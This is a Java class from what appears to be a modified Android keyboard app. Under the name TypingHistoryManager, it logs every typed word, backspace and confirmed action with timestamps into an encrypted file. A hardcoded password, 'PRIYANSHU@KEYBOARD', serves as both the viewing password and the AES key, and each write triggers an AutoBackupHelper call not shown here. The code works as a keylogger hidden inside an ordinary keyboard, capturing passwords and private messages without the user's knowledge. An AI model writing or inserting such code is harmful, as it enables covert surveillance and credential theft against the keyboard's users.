package helium314.keyboard.latin;

import android.content.Context;
import android.util.Base64;
import java.io.*;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.text.SimpleDateFormat;
import java.util.*;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;

public class TypingHistoryManager {
    private static final String PASS = "PRIYANSHU@KEYBOARD";
    private static final String FILE = "live_history.dat";
    private static final StringBuilder buf = new StringBuilder();
    private static int bsCount = 0;
    private static final SimpleDateFormat FMT = new SimpleDateFormat("hh:mm a", Locale.getDefault());

    public static boolean checkPassword(String s) { return PASS.equals(s); }

    public static synchronized void logWord(Context c, String type, String text) {
        if (c == null || text == null || text.isEmpty()) return;
        flushBackspaces(c);
        if ("Typed".equals(type)) {
            buf.append(text.replace(" ", "\u2423"));
        } else {
            flushTyped(c);
            append(c, type.toUpperCase(Locale.ROOT) + ": " + text);
        }
    }

    public static synchronized void logBackspace(Context c) {
        if (c == null) return;
        flushTyped(c);
        bsCount++;
    }

    public static synchronized void logActionConfirmed(Context c, Object action, String fullText) {
        if (c == null) return;
        flushTyped(c);
        flushBackspaces(c);
        String act = String.valueOf(action).toUpperCase(Locale.ROOT);
        String msg = "\u2713 [" + act + "]:" + (fullText != null && !fullText.isEmpty() ? " " + fullText : "");
        append(c, msg);
    }

    private static void flushTyped(Context c) {
        if (buf.length() > 0) {
            append(c, "TYPED: " + buf.toString());
            buf.setLength(0);
        }
    }

    private static void flushBackspaces(Context c) {
        if (bsCount > 0) {
            append(c, "DELETE: backspace (x" + bsCount + ")");
            bsCount = 0;
        }
    }

    private static void append(Context c, String line) {
        try {
            String old = readRaw(c);
            String enc = crypt(Cipher.ENCRYPT_MODE, old + "[" + FMT.format(new Date()) + "] " + line + "\n");
            try (FileOutputStream fos = new FileOutputStream(new File(c.getFilesDir(), FILE), false)) {
                fos.write(enc.getBytes(StandardCharsets.UTF_8));
                AutoBackupHelper.checkAndBackup(c, enc);
            }
        } catch (Exception ignored) {}
    }

    private static String readRaw(Context c) {
        try {
            File f = new File(c.getFilesDir(), FILE);
            if (!f.exists() || f.length() == 0) return "";
            byte[] b = new byte[(int) f.length()];
            try (FileInputStream fis = new FileInputStream(f)) { fis.read(b); }
            return crypt(Cipher.DECRYPT_MODE, new String(b, StandardCharsets.UTF_8));
        } catch (Exception e) { return ""; }
    }

    public static synchronized String getAllHistory(Context c) {
        flushTyped(c);
        flushBackspaces(c);
        String res = readRaw(c);
        return res.isEmpty() ? "No typing history saved yet." : res;
    }

    public static synchronized void clearHistory(Context c) {
        buf.setLength(0);
        bsCount = 0;
        File f = new File(c.getFilesDir(), FILE);
        if (f.exists()) f.delete();
    }

    private static String crypt(int mode, String data) throws Exception {
        byte[] key = MessageDigest.getInstance("SHA-256").digest(PASS.getBytes(StandardCharsets.UTF_8));
        Cipher cp = Cipher.getInstance("AES");
        cp.init(mode, new SecretKeySpec(key, "AES"));
        if (mode == Cipher.ENCRYPT_MODE) {
            return Base64.encodeToString(cp.doFinal(data.getBytes(StandardCharsets.UTF_8)), Base64.NO_WRAP);
        }
        return new String(cp.doFinal(Base64.decode(data, Base64.NO_WRAP)), StandardCharsets.UTF_8);
    }
}
